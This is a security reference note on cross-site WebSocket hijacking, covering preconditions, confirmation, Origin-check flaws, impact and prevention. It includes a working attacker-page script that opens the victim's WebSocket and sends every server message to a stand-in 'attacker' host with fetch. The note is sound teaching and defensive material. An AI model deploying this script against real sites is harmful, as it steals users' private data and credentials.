# Cross-site WebSocket hijacking (CSWSH)

CSWSH is a CSRF vulnerability on the WebSocket HANDSHAKE. It is often the highest-impact WS bug because it
gives the attacker TWO-WAY access (read + write) in the victim's session, unlike normal (write-only) CSRF.

## Precondition
The handshake is authenticated SOLELY by an auto-sent cookie, with:
- no CSRF token / unpredictable value in the request, AND
- no Origin validation (the server accepts the handshake regardless of the `Origin` header).
WebSockets are NOT bound by the Same-Origin Policy, so a page on any origin can open the socket and the
browser attaches the victim's cookie. (Sec-WebSocket-Key does NOT protect it.)

## Confirming
- Inspect the handshake: only a `Cookie`, no token? Origin not checked?
- Open the `wss://` URL from a DIFFERENT origin (a page you control, or a WS client extension). If it
  connects in the victim's session and returns data, it is CSWSH-able. (Same-origin opening proves
  nothing.)

## The exploit (attacker page, delivered to the victim)
```
<script>
  var ws = new WebSocket('wss://vulnerable/chat');
  ws.onopen = function(){ ws.send('READY'); };           // the app's init command
  ws.onmessage = function(e){ fetch('https://attacker/?'+encodeURIComponent(e.data)); };
</script>
```
`READY` (or the app's subscribe/init command) makes the server return sensitive data (e.g. the chat
history); `onmessage` exfiltrates every server message to the attacker. Deliver via the exploit server;
the victim's browser opens the socket in their session and leaks their data. (In the PortSwigger lab the
history includes a "forgot my password" exchange revealing carlos's password.)
Write variant: send messages that perform privileged actions as the victim (edit/delete a document, etc.).

## Origin-validation flaws (why CSWSH exists in the wild)
- No check at all (Coda/Grammarly H1 #535436, $800; Gitpod 2023 -> account takeover).
- Gorilla WebSocket `CheckOrigin` left returning `true` (default-permissive) - instant CSWSH.
- Denylist / substring / wildcard Origin checks (bypassable) instead of a strict allowlist.
- Cross-origin + a cookie scoped to a different subdomain.

## Impact
Perform any WS action as the victim (CSRF) AND read sensitive server->client data (full-duplex): chat
history, account data, credentials -> account takeover.

## Prevention
Validate `Origin` on the handshake against a strict ALLOWLIST (browsers set Origin; JS cannot override
it); add a CSRF token / unpredictable value to the handshake; use `SameSite` cookies; re-validate the
session on long connections. Cross-ref `csrf` (CSWSH is CSRF on the handshake) and `cors` (Origin trust).
